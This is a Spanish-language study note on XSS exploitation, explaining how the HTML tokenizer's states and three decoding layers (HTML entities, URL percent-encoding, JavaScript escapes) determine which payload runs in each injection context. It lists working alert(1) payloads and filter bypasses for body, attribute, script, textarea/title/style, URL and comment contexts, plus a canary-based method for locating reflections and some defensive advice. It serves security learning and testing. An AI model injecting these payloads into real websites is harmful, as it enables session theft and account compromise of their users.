---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
Descripción: "Dónde aterriza tu entrada decide qué payload ejecuta: los estados del tokenizador HTML y cómo se escapa de cada uno"
Fecha de actualización: 2026-12-29
Nota previa: "[[03 - XSS basado en DOM]]"
Nota siguiente: "[[05 - Descubrimiento de XSS]]"
Area: "[[XSS.base|XSS]]"
---
Conocidos los tres tipos de XSS, la pregunta operativa no es *"¿qué payload uso?"* sino <mark style="background: #ADCCFFA6;">*"¿en qué estado del parser aterriza mi entrada?"*</mark>. Un `<svg onload=alert(1)>` que ejecuta en el cuerpo de la página es texto inerte dentro de un `<textarea>`, y un `alert&#40;1&#41;` que ejecuta dentro de un `onclick` no hace nada dentro de un `<script>`. <mark style="background: #8000E1A6;">No hay payloads buenos y malos: hay payloads correctos para un contexto concreto</mark>. Esta nota es el modelo mental que convierte el "probar de la lista" en ingeniería.

# El tokenizador tiene estados, y eso lo explica todo

El parser HTML no lee el documento de forma uniforme. Su tokenizador es una **máquina de estados**: según la etiqueta que acaba de abrir, cambia a un estado distinto, y en cada estado trata los caracteres `<` y `&` de forma diferente. Son cinco los que importan al atacante.

```mermaid
flowchart LR
    D["Data state<br>(cuerpo del documento)"]
    D -->|"&lt;title&gt; &lt;textarea&gt;"| R["RCDATA state"]
    D -->|"&lt;style&gt; &lt;iframe&gt;<br>&lt;xmp&gt; &lt;noembed&gt;"| W["RAWTEXT state"]
    D -->|"&lt;script&gt;"| S["Script data state"]
    D -->|"&lt;plaintext&gt;"| P["PLAINTEXT state<br>(sin retorno)"]
    R -->|"&lt;/title&gt; literal"| D
    W -->|"&lt;/style&gt; literal"| D
    S -->|"&lt;/script&gt; literal"| D
```

| Estado (§ spec) | Lo activan | ¿Se decodifican entidades (`&`)? | ¿Cómo se sale? |
| - | - | - | - |
| **Data state** (13.2.5.1) | El cuerpo normal | Sí | Ya estás fuera: inyecta etiqueta |
| **RCDATA state** (13.2.5.2) | `<title>`, `<textarea>` | <mark style="background: #FFB8EBA6;">**Sí**</mark> | `</title>` / `</textarea>` **literal** |
| **RAWTEXT state** (13.2.5.3) | `<style>`, `<iframe>`, `<xmp>`, `<noembed>`, `<noframes>` | **No** | `</style>`, `</iframe>`… literal |
| **Script data state** (13.2.5.4) | `<script>` | <mark style="background: #FFB8EBA6;">**No**</mark> | `</script>` literal |
| **PLAINTEXT state** (13.2.5.5) | `<plaintext>` | No | <mark style="background: #FF5582A6;">No se sale</mark> — todo lo posterior es texto |

> [!info]+ Fuente primaria
> Los nombres y el comportamiento de los estados salen del [WHATWG HTML Standard § 13.2.5](https://html.spec.whatwg.org/multipage/parsing.html#tokenization). El paso 11 del [algoritmo de parseo de fragmentos](https://html.spec.whatwg.org/multipage/parsing.html#html-fragment-parsing-algorithm) es donde la spec asigna explícitamente cada estado por elemento de contexto: *"Switch the tokenizer to the RCDATA state"*, *"…to the RAWTEXT state"*, *"…to the script data state"*. Detalle que explica un comportamiento raro: para `<noscript>`, la spec dice *"If parser's parser scripting disabled is false, then switch the tokenizer to the RAWTEXT state. Otherwise, leave the tokenizer in the data state"* — <mark style="background: #FFB8EBA6;">el mismo HTML se parsea distinto según si el JS está activado</mark>, que es la raíz de media familia de `mXSS` (ver [[06 - Evasión de filtros XSS y ofuscación]]).

## La asimetría de las entidades: el dato más rentable del tema

De la columna del medio sale la regla que más payloads salva y que casi nadie sabe explicar:

<mark style="background: #FFB86CA6;">Las entidades HTML (`&#40;`, `&lpar;`, `&#x28;`) se decodifican en los valores de atributo, pero **no** dentro de un `<script>`</mark>. El motivo es estructural: el valor de un atributo lo produce el tokenizador decodificando referencias de carácter, y después —si es un `on*`— ese string ya decodificado se compila como cuerpo de función JavaScript. En cambio, el *script data state* no decodifica nada: lo que hay entre `<script>` y `</script>` llega al motor JS byte a byte.

```html
<!-- ✅ EJECUTA: el parser decodifica &#40;&#41; y luego compila alert(1) -->
<a href="#" onclick="alert&#40;1&#41;">click</a>

<!-- ✅ EJECUTA: el esquema javascript: también se decodifica antes de resolver la URL -->
<a href="javascript&colon;alert&#40;1&#41;">click</a>

<!-- ❌ NO EJECUTA: dentro de script data NO hay decodificación; el motor JS ve texto literal -->
<script>alert&#40;1&#41;</script>
```

<mark style="background: #FF5582A6;">Si un filtro bloquea `(` y `)`, los atributos de evento siguen siendo viables y el `<script>` no</mark>. Esa es la decisión que tomas en dos segundos cuando sabes en qué estado estás.

## El corolario inverso: lo que las entidades **no** pueden hacer

El error simétrico es creer que `&quot;` cierra un atributo. No lo hace: el tokenizador **delimita** el valor con la comilla real antes de decodificar las referencias de carácter, así que `&quot;` se convierte en un `"` que ya forma parte del valor, nunca en el delimitador que lo termina.

```html
<!-- El valor es literalmente  ">  — no se cierra nada -->
<input value="&quot;><svg onload=alert(1)>">
```

<mark style="background: #8000E1A6;">Para escapar de un atributo hace falta una comilla **cruda**</mark>; si la aplicación codifica `"` a `&quot;` en la salida, ese contexto está cerrado y toca buscar otro. Lo mismo con `<`: `&lt;script&gt;` nunca crea una etiqueta en ningún estado — produce el *texto* `<script>`.

# Las tres capas de decodificación

La asimetría de arriba es un caso particular de algo más general, y entenderlo completo es lo que separa probar payloads de construirlos. <mark style="background: #ADCCFFA6;">El navegador no decodifica una vez: decodifica en tres pasadas sucesivas, cada una con su propia gramática</mark>, y un valor puede atravesarlas todas antes de ejecutarse.

| Capa | Cuándo actúa | Qué decodifica | Qué tolera además |
| - | - | - | - |
| **1 · Parser HTML** | Al construir el DOM | Referencias de carácter: `&colon;`, `&#58;`, `&#x3a;` | — |
| **2 · Parser de URL** | Al resolver el enlace (p. ej. al hacer clic) | Secuencias porcentuales `%HH` | Esquema insensible a mayúsculas, **descarta** tabuladores, `\n` y `\r` dentro del esquema, ignora espacios al principio y al final |
| **3 · Lexer de JavaScript** | Al compilar el cuerpo de `javascript:` o de un `on*` | Escapes `\uHHHH`, `\xHH`, `\n`, `\t` | — |

Cada capa recibe la salida de la anterior, así que los payloads se **encadenan**:

```html
<!-- Capa 1 decodifica &#x6A; → "j", ya tenemos "javascript:" para la capa 2 -->
<a href="&#x6A;avascript:alert(1)">1</a>

<!-- Capa 2: el esquema sobrevive a mayúsculas, al %-encoding y a un tabulador -->
<a href="JaVaScRiPt:%61lert(1)">2</a>
<a href="java&#9;script:alert(1)">3</a>

<!-- Las tres a la vez: &#x6A; → j (capa 1); %5c%75%30%30%36%31 → \u0061 (capa 2); \u0061 → a (capa 3) -->
<a href="&#x6A;avascript:%5c%75%30%30%36%31lert(1)">4</a>
```

> [!important]+ Por qué esto rompe validadores, no solo filtros
> <mark style="background: #FF5582A6;">Un validador que inspecciona la cadena *antes* de que actúe la capa 1 está mirando un texto distinto del que ejecutará el navegador</mark>. De ahí que la comprobación «¿empieza por `javascript:`?» —el patrón más extendido en librerías de Markdown, LaTeX y diagramas— se salte con una sola entidad. No es un problema de qué caracteres bloqueas: es que validas y normalizas en el orden equivocado. La familia completa de casos reales, con sus CVE, está en [[17 - Renderers de contenido - Markdown, matemáticas y diagramas]].
>
> La regla defensiva se deduce sola: **normalizar primero, validar después**, y permitir por lista blanca de esquemas (`http`, `https`, `mailto`) en lugar de prohibir por lista negra.

# Escapar de cada contexto

Con el estado identificado, la ruptura es mecánica. Lo que sigue es el repertorio real, ordenado por frecuencia en producción.

## Cuerpo HTML (Data state)

El caso fácil: tu entrada ya está donde se parsean etiquetas, así que basta inyectar una que ejecute sola.

```html
<svg onload=alert(1)>
<img src=x onerror=alert(1)>
<details open ontoggle=alert(1)>
```

## Valor de atributo

Dos sub-casos, y la diferencia importa:

```html
<!-- Entre comillas: cerrar comilla + etiqueta -->
<input value="AQUÍ">        →   "><svg onload=alert(1)>

<!-- SIN comillas: no hace falta cerrar nada, basta un espacio -->
<input value=AQUÍ>          →   x onmouseover=alert(1)
```

<mark style="background: #FFB8EBA6;">Un atributo sin comillas es un hallazgo en sí mismo</mark>: no necesitas ni `"` ni `<`, solo un espacio y un nombre de evento, lo que sortea casi cualquier filtro que solo vigile comillas y corchetes.

## Dentro de un `<script>`

Aquí **no** necesitas (ni puedes usar) otra etiqueta `<script>`: el estado ya es *script data*, y lo que hace falta es romper la sintaxis JavaScript.

```javascript
var nombre = 'AQUÍ';        //  ';alert(1)//   o   '-alert(1)-'
var datos  = {"k":"AQUÍ"};  //  "};alert(1);//
var t = `hola ${AQUÍ}`;     //  alert(1)        ← el template literal ya evalúa
```

> [!important]+ El payload que funciona cuando las comillas están escapadas
> Si la app escapa `'` → `\'` dentro del string de JavaScript, el contexto JS está cerrado… pero el **HTML** no. <mark style="background: #FF5582A6;">El tokenizador sale del *script data state* al ver un `</script>` literal, y lo ve también dentro de una cadena de JavaScript</mark> — para el parser HTML una cadena JS no existe, solo bytes. Así que esto ejecuta aunque las comillas estén perfectamente escapadas:
> ```html
> <script>var x = "</script><img src=x onerror=alert(1)>";</script>
> ```
> Es el bypass más fiable del contexto JS y el motivo por el que la codificación correcta para un string dentro de `<script>` debe escapar también `<` y `/`, no solo las comillas. Referencia: [PortSwigger — XSS in JavaScript contexts](https://portswigger.net/web-security/cross-site-scripting/contexts).

## RCDATA y RAWTEXT (`<textarea>`, `<title>`, `<style>`)

La entrada se renderiza como texto, así que primero hay que **cerrar el elemento contenedor** con la etiqueta de cierre literal, y solo entonces inyectar:

```html
</textarea><svg onload=alert(1)>
</title><svg onload=alert(1)>
</style><svg onload=alert(1)>
```

> [!warning]+ El filtro que solo mira `<script>`
> Un filtro que elimina `<script>` pero deja pasar `</textarea>` regala la salida del contexto. Y como RAWTEXT **no** decodifica entidades, un sanitizador que codifique `&` pero no `<` deja ese contexto igual de abierto. Es un patrón frecuente en plantillas hechas a mano.

## URL y `href`

Cuando la entrada construye una URL completa, el vector es el pseudo-protocolo:

```html
<a href="AQUÍ">   →   javascript:alert(1)
```

Si solo controlas la *ruta* y no el esquema, no hay ejecución directa — pero sí [[14 - Client-Side Path Traversal (CSPT)|CSPT]] si ese valor alimenta una petición del propio front-end.

## Comentario HTML

```html
<!-- AQUÍ -->   →   --><svg onload=alert(1)>
```

# Metodología: identificar el contexto en una petición

No adivines el contexto: medíalo. <mark style="background: #ADCCFFA6;">Envía un **canario** único y alfanumérico (sin caracteres que puedan filtrarse) y busca todas sus apariciones en la respuesta</mark>:

```text
zq1canaryzq1
```

Luego, sobre cada aparición:

1. **Localiza el estado**: mira la etiqueta contenedora en el HTML crudo (`CTRL+U`), no en el DOM renderizado del inspector — el inspector ya te muestra el árbol *después* de parsear y te oculta el error de parseo que quizá estés provocando.
2. **Mide qué sobrevive**: envía `zq1'"<>&/\`zq1` y comprueba, carácter a carácter, cuál llega crudo y cuál sale codificado. Esa es la lista de herramientas que tienes.
3. **Cuenta lo que hay que cerrar**: cada comilla y cada etiqueta entre tu canario y el final del contexto.
4. **Repite por aparición**: un mismo parámetro puede reflejarse en tres sitios con tres contextos distintos, y basta que uno sea explotable.

> [!important]+ El reflejo múltiple es una oportunidad, no un detalle
> Un parámetro que aparece en el `<title>`, en un `value=` y dentro de un `<script>` te da **tres contextos con tres codificaciones posiblemente distintas**, porque es habitual que el desarrollador aplique el escape correcto en uno y lo olvide en otro. <mark style="background: #FF5582A6;">Audita cada aparición por separado</mark>; el reflejo "aburrido" del `<title>` es a menudo el único sin codificar.

Cuando el contexto se resiste porque no sabes dónde cae tu entrada, un **polyglot** rompe varios a la vez y sirve de sonda rápida — a costa de ser ruidoso. El detalle de los polyglots, de las codificaciones por capa y de la evasión de filtros está en [[07 - Evasión y ofuscación de XSS]].

Con el contexto como modelo mental, el siguiente paso es encontrar los puntos de inyección de forma sistemática: [[05 - Descubrimiento de XSS]].

> [!info]+ Fuentes de referencia
> - [WHATWG HTML Standard § 13.2.5 Tokenization](https://html.spec.whatwg.org/multipage/parsing.html#tokenization) — los estados y sus nombres normativos.
> - [WHATWG — HTML fragment parsing algorithm](https://html.spec.whatwg.org/multipage/parsing.html#html-fragment-parsing-algorithm) — asignación de estado por elemento de contexto (paso 11).
> - [PortSwigger — XSS contexts](https://portswigger.net/web-security/cross-site-scripting/contexts) — el bypass `</script>` dentro de string JS y el repertorio por contexto.
> - [OWASP — XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) — la codificación correcta para cada contexto, desde el lado defensivo.
> - Snyk Labs — [Same href, different syntax: XSS across content parsers](https://labs.snyk.io/resources/xss-content-parsers/) (Catalin Iovita, 9-abr-2026) — **el modelo de las tres capas de decodificación** y la cadena combinada `&#x6A;avascript:%5c%75%30%30%36%31lert(1)`, con el razonamiento de por qué rompe validadores de esquema.
